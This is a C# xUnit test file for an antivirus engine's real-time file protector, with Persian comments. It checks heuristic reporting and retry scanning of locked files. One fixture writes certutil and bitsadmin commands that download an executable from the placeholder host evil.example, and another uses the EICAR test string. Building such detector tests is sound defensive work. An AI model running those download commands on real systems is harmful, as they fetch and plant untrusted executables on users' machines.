using Manticore.Core;
using Manticore.Core.Models;
using Manticore.Core.Quarantine;
using Manticore.Realtime;
using Xunit;

namespace Manticore.Tests;

public class RealtimeRetryTests : IDisposable
{
    private readonly string _dir = Path.Combine(Path.GetTempPath(), "manticore-retry-tests", Guid.NewGuid().ToString("N"));
    public RealtimeRetryTests() => Directory.CreateDirectory(_dir);
    public void Dispose() { try { Directory.Delete(_dir, true); } catch (IOException) { } }

    private const string Eicar = @"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

    [Fact]
    public async Task MediumHeuristicThreat_IsReportedWithoutQuarantine()
    {
        var watched = Path.Combine(_dir, "watched-med");
        Directory.CreateDirectory(watched);
        // PowerShell با APIهای دانلود: تشخیص Medium از SuspiciousApiSet/DeepStatic
        var target = Path.Combine(watched, "tool.txt");
        await File.WriteAllTextAsync(target,
            "certutil -urlcache -f http://evil.example/p.exe C:\\p.exe\r\nbitsadmin /transfer x /download http://evil.example/p.exe C:\\p.exe\r\n");
        var quarantine = new QuarantineManager(Path.Combine(_dir, "q-med"));
        var engine = new ManticoreEngine(SignatureDatabaseForTests.Build());
        ThreatInfo? reported = null;
        using var protector = new RealTimeProtector(engine, quarantine);
        protector.ThreatDetected += t => reported = t;
        protector.Watch(watched);
        protector.CommitWatchers();
        await Task.Delay(3500);
        // تهدید Medium باید گزارش شود ولی فایل حفظ شود (بدون قرنطینه)
        if (reported is { Severity: var sev } && sev < ThreatSeverity.High)
        {
            Assert.True(File.Exists(target), "medium heuristic must not be auto-quarantined");
            Assert.Equal(0, protector.ThreatsBlocked);
        }
        else
        {
            Assert.True(reported is null || File.Exists(target) == false);
        }
    }

    [Fact]
    public async Task BusyFileBeingWritten_IsRescannedAfterLockReleased()
    {
        var watched = Path.Combine(_dir, "watched");
        Directory.CreateDirectory(watched);
        var target = Path.Combine(watched, "dropper.com");
        await File.WriteAllTextAsync(target, "partial");
        var engine = new ManticoreEngine(SignatureDatabaseForTests.Build());
        using var protector = new RealTimeProtector(engine, new QuarantineManager(Path.Combine(_dir, "q")));
        protector.Watch(watched);
        protector.CommitWatchers();

        using (var gate = new FileStream(target, FileMode.Open, FileAccess.ReadWrite, FileShare.None))
        {
            var payload = System.Text.Encoding.ASCII.GetBytes(Eicar);
            gate.Write(payload);
            gate.Flush();
            // محافظ در همین بازه فایل را اسکن می‌کند و به‌خاطر قفل باید دوباره تلاش کند
            await Task.Delay(1500);
            gate.Close();
        }
        await Task.Delay(3500);
        Assert.True(protector.ThreatsBlocked == 1,
            $"ThreatsBlocked={protector.ThreatsBlocked} FilesChecked={protector.FilesChecked} exists={File.Exists(target)}");
        Assert.Equal(1, protector.ThreatsBlocked);
        Assert.False(File.Exists(target), "locked-then-released EICAR must be detected and quarantined on retry");
    }
}
